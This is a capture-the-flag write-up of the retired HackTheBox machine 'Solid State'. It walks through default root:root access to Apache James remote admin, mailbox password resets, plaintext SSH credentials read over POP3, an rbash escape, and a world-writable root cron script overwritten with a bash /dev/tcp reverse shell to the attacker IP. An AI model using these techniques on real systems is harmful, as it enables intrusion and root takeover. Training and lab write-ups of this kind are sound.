
# HackTheBox — Solid State Writeup
![](images/1.png)

**Difficulty:** Easy
**OS:** Linux
**Target IP:** 10.129.7.56
**Attacker Host:** `iamwhoiam@stp369` (10.10.14.229)

## Overview

Solid State is an easy Linux box centered around a vulnerable Apache James 2.3.2 mail server. The box exposes a default/weak admin credential on the JAMES remote administration port, which allows resetting user mailbox passwords. One mailbox contains plaintext SSH credentials for another user, leading to a restricted shell (`rbash`). Privilege escalation is achieved by discovering a world-writable cron script running as root, which is modified to spawn a reverse shell.

---

## 1. Reconnaissance

![](images/2.png)
```
┌──(iamwhoiam㉿stp369)-[~/quickrecon_pro-]
└─$ sudo ./quickrecon_pro.sh -a -m default 10.129.7.56
```

Initial scan revealed the following open services:

```
22/tcp  open  ssh     OpenSSH 7.4p1 Debian 10+deb9u1 (protocol 2.0)
25/tcp  open  smtp?
80/tcp  open  http    Apache httpd 2.4.25 ((Debian))
110/tcp open  pop3?
119/tcp open  nntp?
```

An extended sweep also found an extra port outside the top 1000:

```
4555/tcp open  rsip?
Running: Linux 3.X|4.X
OS details: Linux 3.10 - 4.11, Linux 3.13 - 4.4, Linux 3.2 - 4.14, Linux 3.8 - 3.16
```

Web content discovery on port 80 uncovered several static files:

```
[200] http://10.129.7.56:80            [Size: 7776]  (ffuf)
[200] http://10.129.7.56:80/LICENSE.txt [Size: 17128] (ffuf)
[200] http://10.129.7.56:80/README.txt  [Size: 963]   (ffuf)
[200] http://10.129.7.56:80/about.html  [Size: 7183]  (ffuf)
[200] http://10.129.7.56:80/index.html  [Size: 7776]  (ffuf)
[200] http://10.129.7.56:80/services.html [Size: 8404] (ffuf)
[301] http://10.129.7.56:80/assets     [Size: 311]   (ffuf)
[301] http://10.129.7.56:80/images     [Size: 311]   (ffuf)
```

The site identified itself as a **Solid State Security** company page — nothing immediately exploitable, but it hinted at the "Cyber team" theme seen later in mail contents.

---

## 2. Foothold via Apache James Remote Admin (Port 4555)

![](images/4.png)
```
┌──(iamwhoiam㉿stp369)-[~/quickrecon_pro-]
└─$ nc 10.129.7.56 4555
```

Port 4555 runs the **JAMES Remote Administration Tool 2.3.2**, which accepted the well-known default credentials:

```
JAMES Remote Administration Tool 2.3.2
Please enter your login and password
Login id:
root
Password:
root
Welcome root. HELP for a list of commands
```

Once authenticated, the `listusers` command revealed the mailbox accounts:
![](images/5.png)
```
listusers
Existing accounts 5
user: james
user: thomas
user: john
user: mindy
user: mailadmin
```

Since James's remote admin interface allows resetting any user's password without knowing the original one, all accounts were reset to a known password (`stp369`):

```
setpassword james stp369
Password for james reset
setpassword thomas stp369
Password for thomas reset
setpassword john stp369
Password for john reset
setpassword mindy stp369
Password for mindy reset
setpassword mailadmin stp369
Password for mailadmin reset
```

### Reading Mail via POP3

With passwords reset, each mailbox was checked over POP3 (port 110) using `telnet`. **james** had no messages. **john**'s mailbox had one:
![](images/6.png)
![](images/7.png)
![](images/8.png)
```
┌──(iamwhoiam㉿stp369)-[~/quickrecon_pro-]
└─$ telnet 10.129.7.56 110
Trying 10.129.7.56...
Connected to 10.129.7.56.
Escape character is '^]'.
+OK solidstate POP3 server (JAMES POP3 Server 2.3.2) ready
USER john
+OK
PASS stp369
+OK Welcome john
LIST
+OK 1 743
1 743
.
RETR 1
+OK Message follows
Subject: New Hires access

John,

Can you please restrict mindy's access until she gets read on to the program. Also make sure that you send her a tempory password to login to her accounts.

Thank you in advance.

Respectfully,
James
```

**mindy**'s mailbox had two messages — a welcome email, and more importantly, her **SSH credentials sent in plaintext**:
![](images/9.png)
![](images/10.png)
![](images/11.png)
```
┌──(iamwhoiam㉿stp369)-[~/quickrecon_pro-]
└─$ telnet 10.129.7.56 110
Trying 10.129.7.56...
Connected to 10.129.7.56.
Escape character is '^]'.
+OK solidstate POP3 server (JAMES POP3 Server 2.3.2) ready
USER mindy
+OK
PASS stp369
+OK Welcome mindy
LIST
+OK 2 1945
1 1109
2 836
.
RETR 2
+OK Message follows
Subject: Your Access

Dear Mindy,

Here are your ssh credentials to access the system. Remember to reset your password after your first login.
Your access is restricted at the moment, feel free to ask your supervisor to add any commands you need to your path.

username: mindy
pass: P@55W0rd1!2@

Respectfully,
James
```

---

## 3. Initial Shell Access
![](images/12.png)
```
┌──(iamwhoiam㉿stp369)-[~/quickrecon_pro-]
└─$ ssh mindy@10.129.7.56
```

Using mindy's leaked credentials over SSH dropped into a **restricted shell (`rbash`)**. The shell blocked basic commands like `whoami` and `id`, but `ls` / `cat` worked, immediately revealing the user flag:

```
mindy@solidstate:~$ whoami
-rbash: whoami: command not found
mindy@solidstate:~$ id
-rbash: id: command not found
mindy@solidstate:~$ ls
bin  user.txt
mindy@solidstate:~$ cat user.txt
38a6f62fcedd5e4aa189081b4eae2432
```

### Breaking Out of rbash
![](images/13.png)
```
┌──(iamwhoiam㉿stp369)-[~/quickrecon_pro-]
└─$ ssh mindy@10.129.7.56 -t bash
```

Forcing `bash` as the login shell via `-t bash` bypassed the `rbash` restrictions and restored full command access (`wget`, `chmod`, etc. became usable):

```
${debian_chroot:+($debian_chroot)}mindy@solidstate:~$ ls
bin  user.txt
${debian_chroot:+($debian_chroot)}mindy@solidstate:~$ pwd
/home/mindy
```

---

## 4. Privilege Escalation

With a working shell, [pspy32](https://github.com/DominicBreuker/pspy) was pulled from the attacker machine (`iamwhoiam@stp369`, `10.10.14.229`) to passively monitor processes for root-owned cron jobs:

```
${debian_chroot:+($debian_chroot)}mindy@solidstate:~$ wget http://10.10.14.229:8000/pspy32
${debian_chroot:+($debian_chroot)}mindy@solidstate:~$ chmod +x pspy32
${debian_chroot:+($debian_chroot)}mindy@solidstate:~$ ./pspy32
```

The pspy output revealed a recurring root cron job:
![](images/14.png)
```
2026/12/28 01:45:01 CMD: UID=0  PID=3346  | /bin/sh -c python /opt/tmp.py
2026/12/28 01:45:01 CMD: UID=0  PID=3348  | rm -r /tmp/*
```

Inspecting `/opt/tmp.py` showed it was **world-writable**:
![](images/16.png)
```
${debian_chroot:+($debian_chroot)}mindy@solidstate:/opt$ cat tmp.py
#!/usr/bin/env python
import os
import sys
try:
     os.system('rm -r /tmp/* ')
except:
     sys.exit()
```

### Exploiting the Writable Cron Script

```
${debian_chroot:+($debian_chroot)}mindy@solidstate:/opt$ nano tmp.py
```

The script was overwritten to spawn a reverse shell back to `10.10.14.229` instead:

```python
#!/usr/bin/env python
import os
import sys
try:
     os.system('bash -c "bash -i >& /dev/tcp/10.10.14.229/369 0>&1"')
except:
     sys.exit()
```

A listener was started on the attacker machine:
![](images/17.png)
```
┌──(iamwhoiam㉿stp369)-[~/Downloads]
└─$ nc -lvnp 369
listening on [any] 369 ...
```

Within a minute, cron executed the script as **root**, and the reverse shell connected back:

```
connect to [10.10.14.229] from (UNKNOWN) [10.129.7.56] 36570
root@solidstate:~# ls
ls
root.txt
root@solidstate:~# cat root.txt
cat root.txt
ecf3a5a44f00c4ac4904034741a1c5c0
```

---
![](images/18.png)


## 5. Summary / Attack Chain

1. **Recon** (`iamwhoiam@stp369`) → found port 4555 (James remote admin) with default `root:root` credentials.
2. **Abuse admin tool** → reset all mailbox passwords to `stp369` via `setpassword`.
3. **Read mail over POP3** → found plaintext SSH credentials for `mindy` (`P@55W0rd1!2@`) in her inbox.
4. **SSH as mindy** → landed in a restricted shell on `solidstate`; bypassed via `ssh mindy@10.129.7.56 -t bash`.
5. **Enumerate with pspy** → spotted a root cron job running a world-writable `/opt/tmp.py`.
6. **Privilege escalation** → overwrote the script to trigger a reverse shell to `10.10.14.229:369` as root.
7. **Root.**

---

## Key Takeaways

- **Never leave default credentials** on administrative interfaces (James remote admin `root:root`).
- **Never send credentials in plaintext email** — mindy's SSH password sitting in her inbox was the direct pivot point.
- **Restricted shells (`rbash`) are easily bypassed** when SSH allows specifying a different shell via `-t`.
- **Cron jobs invoking world-writable scripts** are a classic and easily-missed privilege escalation vector — always audit permissions on anything root's crontab touches.

---

*Writeup based on a personal lab run (`iamwhoiam@stp369`) against the retired HackTheBox machine "Solid State".*
